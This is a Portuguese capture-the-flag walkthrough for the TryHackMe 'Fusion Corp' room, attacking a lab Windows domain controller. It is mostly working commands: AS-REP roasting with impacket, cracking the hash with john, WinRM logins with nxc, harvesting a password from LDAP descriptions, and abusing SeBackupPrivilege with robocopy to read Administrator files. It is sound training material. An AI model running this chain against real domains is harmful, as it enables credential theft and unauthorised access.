# Fusion Corp

- Sala: [TryHackMe - Fusion Corp](https://tryhackme.com/room/fusioncorp)
- Categoria: exploração web e sistemas
- Técnicas: listagem de diretório no IIS, planilha ODS, AS-REP roasting, enumeração LDAP, WinRM e leitura de arquivo com `SeBackupPrivilege`.

## Preparação

Inicie somente a **Lab Machine** e use a Kali local conectada à VPN do TryHackMe. O controlador Windows pode levar de cinco a dez minutos para concluir o boot; aguarde as portas necessárias abrirem antes de concluir que um serviço está filtrado. Defina o IP mostrado na sala e identifique IIS, Kerberos, LDAP, SMB e WinRM:

```bash
export IP='<IP_DA_LAB>'
nmap -Pn -sV -p 53,80,88,389,445,5985 "$IP"
```

## Tarefa 1, pergunta 1 - User 1

### Da planilha à primeira conta

Enumere o servidor web. Na instância analisada, `/backup/` tinha listagem de diretório habilitada e expunha `employees.ods`. O caminho é **singular**; `/backups/` não existia. Baixe a planilha e use o [auxiliar ODS](scripts/fusion_corp_ods.py) para listar as células sem instalar um editor gráfico. A segunda coluna contém os nomes de usuário do domínio:

```bash
curl -sS "http://$IP/backup/"
curl -sS -o employees.ods "http://$IP/backup/employees.ods"
python3 scripts/fusion_corp_ods.py employees.ods
python3 scripts/fusion_corp_ods.py employees.ods \
  | cut -f2 | tail -n +2 > users.txt
```

O controlador anuncia o domínio `fusion.corp`. Peça um AS-REP para cada nome da lista, sem senha. Uma conta da planilha respondeu com um hash porque não exigia pré-autenticação Kerberos. O arquivo `asrep.hash` é um artefato **local** para o ataque de dicionário:

```bash
impacket-GetNPUsers fusion.corp/ -dc-ip "$IP" \
  -usersfile users.txt -no-pass -format john \
  -outputfile asrep.hash
gzip -dc /usr/share/wordlists/rockyou.txt.gz \
  | john --stdin --format=krb5asrep asrep.hash
john --show --format=krb5asrep asrep.hash
```

Na VM analisada, a conta válida era `lparker`. Copie **a senha recuperada na sua instância** para uma variável local e confira o acesso WinRM. O comando PowerShell lê a flag do Desktop dessa conta:

```bash
read -rsp 'Senha de lparker: ' LPASS; printf '\n'
nxc winrm "$IP" -u lparker -p "$LPASS" \
  -X 'Get-Content C:\Users\lparker\Desktop\flag.txt'
```

Envie a flag da saída na pergunta **User 1**.

Resposta: `THM{c10...}`

## Tarefa 1, pergunta 2 - User 2

As credenciais de `lparker` também permitem consultar o diretório. Enumere usuários e leia o atributo `Description`. Na instância analisada, a descrição de `jmurphy` continha uma senha em texto claro. Não é necessário adivinhar nem pulverizar senhas:

```bash
nxc ldap "$IP" -u lparker -p "$LPASS" --users
```

Coloque a senha encontrada na variável local e leia a flag da segunda conta pelo WinRM:

```bash
read -rsp 'Senha de jmurphy: ' JPASS; printf '\n'
nxc winrm "$IP" -u jmurphy -p "$JPASS" \
  -X 'Get-Content C:\Users\jmurphy\Desktop\flag.txt'
```

Envie a flag da saída na pergunta **User 2**.

Resposta: `THM{b4a...}`

## Tarefa 1, pergunta 3 - User 3

Verifique o token da conta `jmurphy`. A saída da VM analisada mostrou `SeBackupPrivilege` e `SeRestorePrivilege` **Enabled**. Isso permite ao `robocopy /B` abrir um arquivo protegido em modo de backup, ignorando a ACL comum. Como a pergunta pede apenas a flag do terceiro usuário, copie **somente** `flag.txt` do Desktop de `Administrator` para um diretório temporário diferente do Desktop de `jmurphy`:

```bash
nxc winrm "$IP" -u jmurphy -p "$JPASS" -X 'whoami /priv'
nxc winrm "$IP" -u jmurphy -p "$JPASS" \
  -X 'robocopy C:\Users\Administrator\Desktop C:\Windows\Temp\FusionFlag flag.txt /B /COPY:DAT'
nxc winrm "$IP" -u jmurphy -p "$JPASS" \
  -X 'Get-Content C:\Windows\Temp\FusionFlag\flag.txt'
```

Confirme no relatório do `robocopy` que um arquivo foi copiado e nenhum falhou. O último comando entrega a terceira flag sem extrair `NTDS.dit`, os hives do registro ou outras contas do domínio. Envie a resposta, encerre a Lab Machine e apague os artefatos locais usados na análise, sobretudo `employees.ods`, `users.txt` e `asrep.hash`.

Resposta: `THM{f72...}`

## Arquivos auxiliares

- [fusion_corp_ods.py](scripts/fusion_corp_ods.py): lê as células da planilha OpenDocument exposta no IIS e apresenta os nomes de usuário do domínio.
